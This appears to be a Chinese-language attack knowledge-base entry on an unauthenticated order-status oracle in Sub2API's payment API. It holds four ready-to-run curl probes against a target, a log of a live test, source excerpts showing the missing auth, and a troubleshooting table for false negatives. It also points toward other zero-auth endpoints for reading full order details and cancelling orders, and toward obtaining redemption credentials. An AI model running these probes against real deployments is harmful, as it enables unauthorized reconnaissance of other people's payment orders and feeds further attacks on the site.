# Sub2API /api/v1/payment/public/orders/verify 零鉴权订单存在性 + 支付状态 oracle

## 一句话结论

`POST /api/v1/payment/public/orders/verify` 挂在 Gin 的 `payment/public` 路由组上，**该组没有挂任何中间件**
（同前缀 `payment` 的 authenticated 子组挂了 `jwtAuth + BackendModeUserGuard + panelRateLimiter.Global()`），
handler `VerifyOrderPublic` 也没有 `requireAuth`。零凭据提交任意 `out_trade_no` 即按「是否存在」二分：

- 不存在 → `404 / 61B` `{"code":404,"message":"order not found","reason":"NOT_FOUND"}`
- 存在 → `200` + `buildPublicOrderVerifyResult`（`out_trade_no` / `status` / `paid` / `created_at` / `expires_at` / `paid_at` / `completed_at`）

受单号随机段（`sub2_` + `YYYYMMDD` + 8 位 base62 ≈ 62^8 ≈ 2.18e14）限制**不可枚举**，故定 low：
它是一条「知道单号就能确认存在性 + 支付状态」的窄口 oracle，含 `paid`/`paid_at`/`completed_at` 但也仅此而已。

## 前置条件

- 目标为 Sub2API 部署（指纹：Go + Gin，`/api/v1/payment/plans` 回 401 68B `{"code":"UNAUTHORIZED","message":"Authorization header is required"}`）。
- 零账号 / 零 Cookie / 零 Authorization / 零 orderProof。
- 需一个 `out_trade_no`（格式 `sub2_YYYYMMDD` + 8 位 base62 随机；可从分享链接、客服、通知邮件、日志、或匿名建单取得）。
- 该实例常见 nginx 反代要求 `Host: localhost`；必须 `--noproxy '*'` 直连（走代理会 TLS EOF / 改写响应）。

## 四发定位（判据有分辨力才敢下结论）

```bash
H='https://<target>'; UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
C=(--noproxy '*' -sS -k -A "$UA" -H 'Host: localhost')

# ① 未注册路径阴性对照：gin NoRoute 纯文本（不是 JSON）
curl "${C[@]}" -w '\n[%{http_code} %{size_download}B]\n' "$H/api/v1/zz-nx-<rand>"
#   期望 404 / 18B 「404 page not found」（md5 53af239ee5d3e261545dededcb6ffd57）
#   ⇒ 证明后面 404/61B 的 JSON 不是全站兜底，而是业务层真查了库

# ② payment 组确实挂载、authenticated 子组真被 jwtAuth 拦
curl "${C[@]}" -w '\n[%{http_code} %{size_download}B]\n' "$H/api/v1/payment/plans"
#   期望 401 / 68B {"code":"UNAUTHORIZED","message":"Authorization header is required"}
#   ⇒ 对照：同前缀其它路由要 JWT，唯 public 组不要

# ③ 目标路由匿名可达且无任何认证中间件（空体进业务校验层）
curl "${C[@]}" -X POST -H 'Content-Type: application/json' -d '' \
     -w '\n[%{http_code} %{size_download}B]\n' "$H/api/v1/payment/public/orders/verify"
#   期望 400 / 45B {"code":400,"message":"Invalid request: EOF"}
#   ⇒ 400（validator）而非 401/403，说明已过鉴权层进到 handler

# ④ 主判据：存在性二态
curl "${C[@]}" -X POST -H 'Content-Type: application/json' \
     -d '{"out_trade_no":"BTT-NONEXIST-<rand>"}' \
     -w '\n[%{http_code} %{size_download}B]\n' "$H/api/v1/payment/public/orders/verify"
#   期望 404 / 61B {"code":404,"message":"order not found","reason":"NOT_FOUND"}
#   换成真实单号 → 200 + status/paid/paid_at/completed_at ⇒ oracle 成立
```

## 实测台账（task#202 / finding 2675，2026-11-12 05:17–05:18 UTC）

| # | 请求 | 响应 | 作用 |
|---|---|---|---|
| 1 | `GET /api/v1/zz-nx-ad8f4cec` | 404 / 18B `404 page not found`，text/plain，md5 53af239e… | 阴性对照，排除通配响应 |
| 2 | `GET /api/v1/payment/plans` | 401 / 68B `{"code":"UNAUTHORIZED","message":"Authorization header is required"}` | 证明 payment 组已挂载、兄弟路由要 JWT |
| 3 | `POST …/payment/public/orders/verify`（空体） | 400 / 45B `{"code":400,"message":"Invalid request: EOF"}` | 已进业务校验层，public 组无中间件 |
| 4 | 同上，`{"out_trade_no":"BTT-NONEXIST-54e52fb8"}` | 404 / 61B `{"code":404,"message":"order not found","reason":"NOT_FOUND"}`，md5 1ea61cd9… | 存在性否定档 |

阳性侧判据来自源码与线上行为互证（零发包）：

```go
// backend/internal/server/routes/payment.go:53-58
public := v1.Group("/payment/public")   // Public payment endpoints (no auth)
public.POST("/orders/verify", paymentHandler.VerifyOrderPublic)
public.POST("/orders/resolve", paymentHandler.ResolveOrderPublicByResumeToken)
// 该 Group 无 .Use(...)；对照同文件 :26-27 的 authenticated 组（jwtAuth + BackendModeUserGuard + panelRateLimiter.Global()）

// backend/internal/handler/payment_handler.go:565-580 VerifyOrderPublic 无 requireAuth
// （对比同文件 :456-462 VerifyOrder 首行即 requireAuth）

// backend/internal/service/payment_order_lifecycle.go:344-357
o, err := s.entClient.PaymentOrder.Query().Where(paymentorder.OutTradeNo(outTradeNo)).Only(ctx)
if err != nil { return nil, infraerrors.NotFound("NOT_FOUND", "order not found") }
// ⇒ 命中/未命中走两条不同 HTTP 状态，存在性可分辨

// backend/internal/handler/payment_handler.go:511-521 buildPublicOrderVerifyResult 回：
// out_trade_no / status / paid / created_at / expires_at / paid_at / completed_at
// 源码注释原文（:509-510）：
//   // PublicOrderVerifyResult is returned by the legacy anonymous out_trade_no
//   // lookup. Keep this intentionally minimal because out_trade_no is not secret.
```

## 为什么只定 low（能力边界，别高估）

1. **不可枚举**：`payment_service.go:58-63` → `orderIDPrefix("sub2_") + time.Now().Format("20060102") + generateRandomString(8)`，
   charset 62 ⇒ 62^8 ≈ 2.18e14；按 ≥2.5s/发穷举不可行。`payment_order.go:227-243` 另有 5 次唯一性重试。
2. **回显极窄**：只回状态位与时间戳，**不含金额 / 邮箱 / 支付方式 / 交付字段 / cdkey** ⇒ 即便命中也不能直取兑换凭证。
3. 这是「订单状态 oracle」，不是「订单详情读取」。若目标是拿凭证，得另找 `/api/v1/payment/orders/*`（需 JWT）或交付面。

## 失败 / 假阴性排查

| 现象 | 原因 / 处置 |
|---|---|
| `000` / TLS EOF / 502 | 走了代理；或漏了 `Host: localhost`。`--noproxy '*'` + `-H 'Host: localhost'` |
| 目标路由回 **401 / 68B** `Authorization header is required` | 该版本已把 `/orders/verify` 挪进 authenticated 组，本条不成立 |
| 回 **404 / 18B** `404 page not found`（纯文本） | 路由不存在（版本不同/前缀不同），不是 oracle；换前缀或先 `/payment/plans` 判活 |
| 回 400 但 message 不是 `Invalid request: EOF` | 进的是别的 handler；核对 body 字段名是否为 `out_trade_no` |
| 真实单号也回 404 | 单号格式/字段名不对（试 `order_id` 或看前端 bundle 的请求体），或该单已过期清理 |
| 只打了一个不存在单号就下结论 | 无法证明 404 是「查库未命中」还是「路由/兜底」；必须补 ① 的 18B 纯文本阴性对照 |
| 想靠它遍历订单 | 随机段 62^8，放弃；改找批量列举面（列表接口需 JWT） |

## 关联

- 同目标其它订单面：kb#27536（`GET /api/pay/orders/{id}` 零凭据读全量订单详情，BOLA）、kb#27585（`POST /api/pay/orders/{id}/cancel` 零鉴权取消）。
- 本条是同一站点**另一套**（Sub2API 的 `/api/v1/payment` 域）的窄口 oracle，价值在于「判据三态可分」的方法：18B 纯文本 / 401-68B / 400-45B / 404-61B 四档锚点。